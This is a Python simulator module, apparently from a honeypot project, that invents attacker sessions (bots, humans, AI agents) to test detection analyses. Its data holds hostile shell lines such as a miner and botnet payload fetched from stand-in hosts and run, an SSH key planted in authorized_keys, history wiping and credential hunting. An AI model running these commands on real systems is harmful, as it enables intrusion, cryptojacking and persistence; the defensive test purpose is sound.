"""Invented visitors, whose nature is known: to test the analyses, never to describe reality.

Events go through the same format and the same ingestion as those of real sensors, with the engine
name "simulator". Behaviours overlap on purpose: some scripts wait, some people paste, some agents hurry.
"""

from __future__ import annotations

import random
import time

from .events import make
from .ingest import Ingestor, session_key
from .store import Store
from .world import World

SENSORS = {"ssh": "web01-ssh", "telnet": "files01", "http": "web01-http"}
CLIENTS = {
    "script": ["SSH-2.0-Go", "SSH-2.0-libssh_0.10.6", "SSH-2.0-libssh2_1.11.0", "SSH-2.0-paramiko_3.4.0"],
    "human": ["SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13", "SSH-2.0-PuTTY_Release_0.81", "SSH-2.0-OpenSSH_9.9"],
    "agent": ["SSH-2.0-paramiko_3.5.1", "SSH-2.0-OpenSSH_9.6p1 Ubuntu-3ubuntu13", "SSH-2.0-AsyncSSH_2.21.0"],
}  # fmt: skip
WALLET = "4" + "8" + "Demo" * 23 + "D"
MINER = "cd /tmp && wget -q http://{host}/x/{name} -O .d && chmod 777 .d && ./.d -o stratum+tcp://{host}:3333 -u " + WALLET[:40]  # fmt: skip
FAMILIES = {
    # name: (delivery host, lines); {n} varies from one session to another
    "mineur": ("cdn.moonrig.example", ["uname -a", "nproc", MINER, "crontab -l | grep -v moonrig | crontab -", "history -c"]),
    "botnet": ("198.51.100.77", ["/bin/busybox TSUNAMI", "cd /tmp || cd /var/run || cd /mnt", "wget http://{host}/bins/{name}.sh; chmod 777 {name}.sh; sh {name}.sh", "rm -rf {name}.sh"]),
    "cle-ssh": ("203.0.113.90", ["mkdir -p ~/.ssh", "echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDecoyDecoyDecoyDecoyDecoyDecoyDecoyDec ops@decoy' >> ~/.ssh/authorized_keys", "chmod 600 ~/.ssh/authorized_keys", "uname -s -v -n -r -m"]),
}  # fmt: skip
HUMAN = [
    "whoami", "id", "ls", "ls -la", "pwd", "uname -a", "cat /etc/passwd", "ps aux", "cd /var/www", "ls -la", "cd ..",
    "cat /etc/hosts", "netstat -tlnp", "sudo -l", "history", "w", "df -h", "cat /etc/crontab", "find / -name '*.conf'",
]  # fmt: skip
TYPOS = {"ls": "sl", "cat": "cta", "whoami": "whomai", "ps": "pss", "cd": "cdd", "uname": "unmae"}
AGENT = [
    'echo "=== System ===" && uname -a && cat /etc/os-release | head -5',
    "id; sudo -l 2>/dev/null",
    "ls -la /home /srv /opt 2>/dev/null",
    "cat /etc/passwd | grep -v nologin",
    'echo "=== Network ===" && ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null',
    "find / -perm -4000 -type f 2>/dev/null | head -20",
    "crontab -l 2>/dev/null; ls -la /etc/cron* 2>/dev/null",
    "# check for credentials in the web root\ngrep -rniE 'password|secret' /var/www 2>/dev/null | head -20",
    "ps aux --sort=-%mem | head -15",
    'echo "--- done ---"',
]


class Simulator:
    def __init__(self, store: Store, world: World, seed: int = 11):
        self.store, self.world = store, world
        self.rng = random.Random(seed)  # noqa: S311 - repeatable test data
        self.ingest = Ingestor(store, lures=world)
        self.count = 0

    # --- building blocks
    def address(self, pool: int | None = None) -> str:
        block = self.rng.choice(["192.0.2", "198.51.100", "203.0.113"])
        return f"{block}.{pool if pool is not None else self.rng.randint(1, 250)}"

    def session(self, kind: str, protocol: str, start: float, steps: list, *, ip: str, user: str, password: str, typed=False, mode="shell", client: str = "") -> float:  # fmt: skip
        """`steps` are (pause before, line, output, status). Returns the time of the end."""
        self.count += 1
        sid, sensor, rng = f"sim{self.count}", SENSORS[protocol], self.rng
        events, clock = [], start
        client = client or rng.choice(CLIENTS[kind])

        def put(what: str, data: dict) -> None:
            events.append(make(sensor, "simulator", protocol, sid, ip, 40000, clock, what, data, str(len(events))))  # fmt: skip

        put("session.start", {"host": sensor})
        put("client", {"version": client})
        if protocol != "http":
            clock += rng.uniform(0.3, 1.2) if kind == "script" else rng.uniform(1, 6)
            put("auth", {"method": "password", "username": user, "password": password, "accepted": True})  # fmt: skip
        for pause, line, output, status in steps:
            clock += pause
            if protocol == "http":
                method, path = line.split(" ", 1)
                put("request", {"method": method, "path": path, "user_agent": client, "status": status})  # fmt: skip
                continue
            if mode == "shell":
                put(
                    "output",
                    {
                        "t": max(0, clock - pause - start),
                        "text": f"{user}@{sensor.split('-')[0]}:~$ ",
                    },
                )
            if typed:
                for ch in line:
                    if rng.random() < 0.035:
                        clock += rng.uniform(0.1, 0.4)
                        put("output", {"t": clock - start, "text": "x"})
                        clock += rng.uniform(0.15, 0.5)
                        put("output", {"t": clock - start, "text": "\b \b"})
                    clock += max(0.045, rng.lognormvariate(-1.9, 0.5))
                    put("output", {"t": clock - start, "text": ch})
            elif mode == "shell":
                put("output", {"t": clock - start, "text": line + "\r\n"})
            if typed:
                put("output", {"t": clock - start, "text": "\r\n"})
            if mode == "shell" and output:
                put("output", {"t": clock - start + 0.03, "text": output.replace("\n", "\r\n")})
            put("command", {"line": line, "output": output, "mode": mode, "status": status, "duration_ms": rng.uniform(2, 40), "answer": "local"})  # fmt: skip
        clock += rng.uniform(0.2, 4)
        put("session.end", {"reason": "closed"})
        _, _, error = self.ingest.accept(events, sensor)
        if error:
            raise ValueError(error)
        self.store.update_session(session_key(sensor, sid), label=kind)
        return clock

    # --- the three natures
    def script(self, start: float, family: str | None = None) -> None:
        rng = self.rng
        family = family or rng.choice(list(FAMILIES))
        host, lines = FAMILIES[family]
        name = rng.choice(["arm7", "x86_64", "mips", "k", "sshd"])
        steady = rng.uniform(0.02, 0.3) if rng.random() < 0.85 else rng.uniform(1.0, 4.0)
        steps = [(steady * rng.uniform(0.9, 1.1), x.format(host=host, name=name), "", 0) for x in lines]  # fmt: skip
        mode = "exec" if rng.random() < 0.4 else "shell"
        if mode == "exec" and rng.random() < 0.5:
            steps = [(steady, "; ".join(s[1] for s in steps), "", 0)]
        protocol = "telnet" if family == "botnet" else "ssh"
        self.session("script", protocol, start, steps, ip=self.address(), user="root", password=rng.choice(["admin", "1234", "root123"]), mode=mode)  # fmt: skip

    def human(self, start: float) -> None:
        rng = self.rng
        lines = rng.sample(HUMAN, rng.randint(5, 13))
        steps = []
        for line in lines:
            word = line.split()[0]
            if word in TYPOS and rng.random() < 0.25:
                steps.append((rng.lognormvariate(1.4, 0.8), TYPOS[word] + line[len(word) :], f"-bash: {TYPOS[word]}: command not found\n", 127))  # fmt: skip
            steps.append((rng.lognormvariate(1.6, 0.9), line, "", 0))
        typed = rng.random() < 0.8  # Cowrie does not record keys, and some people paste
        self.session("human", rng.choice(["ssh", "ssh", "telnet"]), start, steps, ip=self.address(), user="deploy", password=rng.choice(["Bonjour1", "deploy"]), typed=typed)  # fmt: skip

    def agent(self, start: float) -> None:
        rng = self.rng
        steps = [
            (
                rng.lognormvariate(1.5, 0.5) if rng.random() < 0.9 else rng.uniform(0.3, 1.2),
                x,
                "",
                0,
            )
            for x in rng.sample(AGENT, rng.randint(4, 9))
        ]
        if rng.random() < 0.6:
            steps.insert(2, (rng.uniform(2, 8), "cat /srv/doc/LISEZMOI.txt", self.world.note(), 0))
            if rng.random() < 0.6:
                steps.insert(3, (rng.uniform(2, 8), self.world.marker_command, f"-bash: {self.world.marker_command.split()[0]}: command not found\n", 127))  # fmt: skip
        mode = "exec" if rng.random() < 0.5 else "shell"
        self.session("agent", "ssh", start, steps, ip=self.address(), user="root", password=rng.choice(["admin", "root"]), mode=mode)  # fmt: skip

    def journey(self, start: float, kind: str = "human") -> None:
        """Reads an account on the web site, uses it on files01, finds another, comes back by SSH."""
        rng, w = self.rng, self.world
        backup, deploy = w.lures["backup-account"], w.lures["deploy-account"]
        ip, typed = self.address(), kind == "human"

        def wait() -> float:
            return rng.uniform(3, 20) if kind != "script" else 0.2

        end = self.session(kind, "http", start, [(0.4, "GET /", "", 200), (wait(), "GET /robots.txt", "", 200), (wait(), "GET /.env", "", 200)], ip=ip, user="", password="", client="Mozilla/5.0 (X11; Linux x86_64) Firefox/145.0" if typed else "python-requests/2.32")  # fmt: skip
        steps = [(wait(), "ls -la /srv/sauvegarde", "envoi-web01.sh\n", 0), (wait(), "cat /srv/sauvegarde/envoi-web01.sh", w.files("files01")["/srv/sauvegarde/envoi-web01.sh"].content, 0), (wait(), "exit", "", 0)]  # fmt: skip
        end = self.session(kind, "telnet", end + rng.uniform(60, 900), steps, ip=ip, user=backup.username, password=backup.password, typed=typed)  # fmt: skip
        if rng.random() < 0.5:
            ip = self.address()  # the address changes, the password gives the visitor away
        steps = [(wait(), "id", "", 0), (wait(), "sudo -l", "", 0), (wait(), "cat /etc/shadow", "", 1), (wait(), "exit", "", 0)]  # fmt: skip
        self.session(kind, "ssh", end + rng.uniform(60, 3600), steps, ip=ip, user=deploy.username, password=deploy.password, typed=typed)  # fmt: skip

    def population(self, scripts: int = 40, humans: int = 14, agents: int = 12, journeys: int = 4, days: float = 6) -> int:  # fmt: skip
        now, rng = time.time(), self.rng
        waves = {f: now - rng.uniform(1, days) * 86400 for f in FAMILIES}
        for _ in range(scripts):
            family = rng.choice(list(FAMILIES))
            self.script(min(now - 600, waves[family] + abs(rng.gauss(0, 0.5)) * 86400), family)
        for _ in range(humans):
            self.human(now - rng.uniform(0.05, days) * 86400)
        for _ in range(agents):
            self.agent(now - rng.uniform(0.05, days) * 86400)
        for i in range(journeys):
            self.journey(now - rng.uniform(0.2, days) * 86400, "agent" if i % 4 == 3 else "human")
        self.store._compact()
        return self.count
